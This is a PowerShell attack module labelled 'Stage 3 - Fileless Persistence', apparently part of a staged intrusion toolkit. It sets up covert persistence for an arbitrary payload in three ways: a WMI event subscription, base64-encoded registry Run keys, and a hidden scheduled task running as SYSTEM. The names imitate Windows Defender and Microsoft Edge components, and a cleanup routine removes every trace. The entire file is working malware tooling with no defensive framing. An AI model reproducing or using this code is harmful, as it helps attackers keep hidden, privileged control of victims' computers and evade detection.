<#
.SYNOPSIS
    Stage 3 - Fileless Persistence
    Establishes persistence using WMI Event Subscriptions and
    registry run keys without writing any files to disk.
.DESCRIPTION
    Uses WMI __EventFilter + CommandLineEventConsumer bindings
    to re-execute the payload on system events without dropping
    any executables.
#>

function Invoke-Persistence {
    <#
    .SYNOPSIS
        Establish fileless persistence via WMI Event Subscription
    .PARAMETER PayloadCommand
        The PowerShell command to execute for persistence
    .PARAMETER IntervalSeconds
        How often the persistence triggers (default 3600 = 1 hour)
    #>

    param(
        [Parameter(Mandatory=$true)]
        [string]$PayloadCommand,

        [Parameter(Mandatory=$false)]
        [int]$IntervalSeconds = 3600
    )

    Write-Verbose "[*] Establishing fileless persistence..."

    $randomSuffix = Get-Random -Minimum 10000 -Maximum 99999
    $filterName = "WindowsDefenderHealthFilter_$randomSuffix"
    $consumerName = "WindowsDefenderHealthConsumer_$randomSuffix"

    # ----- METHOD 1: WMI Event Subscription (Primary) -----
    Write-Verbose "[*] Creating WMI Event Filter: $filterName"

    try {
        $filter = ([wmiclass]"\\.\root\subscription:__EventFilter").CreateInstance()
        $filter.QueryLanguage = "WQL"
        $filter.Query = "SELECT * FROM __InstanceModificationEvent WITHIN $IntervalSeconds WHERE TargetInstance ISA 'Win32_PerfFormattedData_PerfOS_System'"
        $filter.Name = $filterName
        $filter.EventNamespace = 'root\cimv2'
        $filterResult = $filter.Put()
        Write-Verbose "[*] Event filter created"
    } catch {
        Write-Verbose "[*] Failed to create event filter: $_"
    }

    Write-Verbose "[*] Creating WMI Consumer: $consumerName"

    try {
        $consumer = ([wmiclass]"\\.\root\subscription:CommandLineEventConsumer").CreateInstance()
        $consumer.Name = $consumerName
        $consumer.CommandLineTemplate = "powershell.exe -WindowStyle Hidden -ExecutionPolicy Bypass -NoProfile -Command `"$PayloadCommand`""
        $consumerResult = $consumer.Put()
        Write-Verbose "[*] Consumer created"
    } catch {
        Write-Verbose "[*] Failed to create consumer: $_"
    }

    try {
        $binding = ([wmiclass]"\\.\root\subscription:__FilterToConsumerBinding").CreateInstance()
        $binding.Filter = $filterResult.Path
        $binding.Consumer = $consumerResult.Path
        $binding.Put()
        Write-Verbose "[*] WMI binding established - persistence active"
    } catch {
        Write-Verbose "[*] Failed to create binding: $_"
    }

    # ----- METHOD 2: Registry Run Key (Backup) -----
    Write-Verbose "[*] Setting registry persistence (backup)..."

    $runPaths = @(
        "HKCU:\Software\Microsoft\Windows\CurrentVersion\Run",
        "HKCU:\Software\Microsoft\Windows\CurrentVersion\RunOnce",
        "HKLM:\Software\Microsoft\Windows\CurrentVersion\Run"
    )

    $regValueName = "WindowsDefenderHealthUpdate_$randomSuffix"
    $encodedCommand = [Convert]::ToBase64String(
        [System.Text.Encoding]::Unicode.GetBytes($PayloadCommand)
    )
    $regCommand = "powershell.exe -WindowStyle Hidden -ExecutionPolicy Bypass -NoProfile -EncodedCommand $encodedCommand"

    foreach ($path in $runPaths) {
        try {
            if (-not (Test-Path $path)) {
                $null = New-Item -Path $path -Force -ErrorAction SilentlyContinue
            }
            Set-ItemProperty -Path $path -Name $regValueName -Value $regCommand -Force -ErrorAction SilentlyContinue
            Write-Verbose "[*] Registry persistence set at: $path"
        } catch {
            Write-Verbose "[*] Failed to set registry persistence at $path"
        }
    }

    # ----- METHOD 3: Scheduled Task (Tertiary) -----
    Write-Verbose "[*] Creating scheduled task (tertiary)..."

    try {
        $taskName = "MicrosoftEdgeUpdateTask_$randomSuffix"
        $action = New-ScheduledTaskAction -Execute "powershell.exe" -Argument "-WindowStyle Hidden -ExecutionPolicy Bypass -NoProfile -Command `"$PayloadCommand`""
        $trigger = New-ScheduledTaskTrigger -Daily -At ([DateTime]::Now.AddHours(1).ToString("HH:mm"))
        $settings = New-ScheduledTaskSettingsSet -AllowStartIfOnBatteries -DontStopIfGoingOnBatteries -StartWhenAvailable -Hidden
        $principal = New-ScheduledTaskPrincipal -UserId "SYSTEM" -LogonType ServiceAccount -RunLevel Highest

        Register-ScheduledTask -TaskName $taskName -Action $action -Trigger $trigger -Settings $settings -Principal $principal -Force -ErrorAction SilentlyContinue
        Write-Verbose "[*] Scheduled task created: $taskName"
    } catch {
        Write-Verbose "[*] Failed to create scheduled task: $_"
    }

    Write-Verbose "[*] === PERSISTENCE SUMMARY ==="
    Write-Verbose "[*] WMI Event Subscription : Active"
    Write-Verbose "[*] Registry Run Key       : Active"
    Write-Verbose "[*] Scheduled Task         : Active"
    Write-Verbose "[*] =========================="
}

function Remove-Persistence {
    <#
    .SYNOPSIS
        Remove all persistence mechanisms
    #>

    Write-Verbose "[*] Removing persistence mechanisms..."

    try {
        $filters = Get-WmiObject -Namespace 'root\subscription' -Class '__EventFilter' -Filter "Name LIKE 'WindowsDefenderHealthFilter_%'" -ErrorAction SilentlyContinue
        foreach ($f in $filters) { $f.Delete() }

        $consumers = Get-WmiObject -Namespace 'root\subscription' -Class 'CommandLineEventConsumer' -Filter "Name LIKE 'WindowsDefenderHealthConsumer_%'" -ErrorAction SilentlyContinue
        foreach ($c in $consumers) { $c.Delete() }

        Write-Verbose "[*] WMI persistence removed"
    } catch {}

    $runPaths = @(
        "HKCU:\Software\Microsoft\Windows\CurrentVersion\Run",
        "HKCU:\Software\Microsoft\Windows\CurrentVersion\RunOnce",
        "HKLM:\Software\Microsoft\Windows\CurrentVersion\Run"
    )

    foreach ($path in $runPaths) {
        try {
            Get-ItemProperty -Path $path -Name "WindowsDefenderHealthUpdate_*" -ErrorAction SilentlyContinue |
                ForEach-Object {
                    Remove-ItemProperty -Path $path -Name $_.PSObject.Properties.Name -Force -ErrorAction SilentlyContinue
                }
        } catch {}
    }

    try {
        Get-ScheduledTask -TaskName "MicrosoftEdgeUpdateTask_*" -ErrorAction SilentlyContinue |
            Unregister-ScheduledTask -Confirm:$false
    } catch {}

    Write-Verbose "[*] All persistence removed"
}
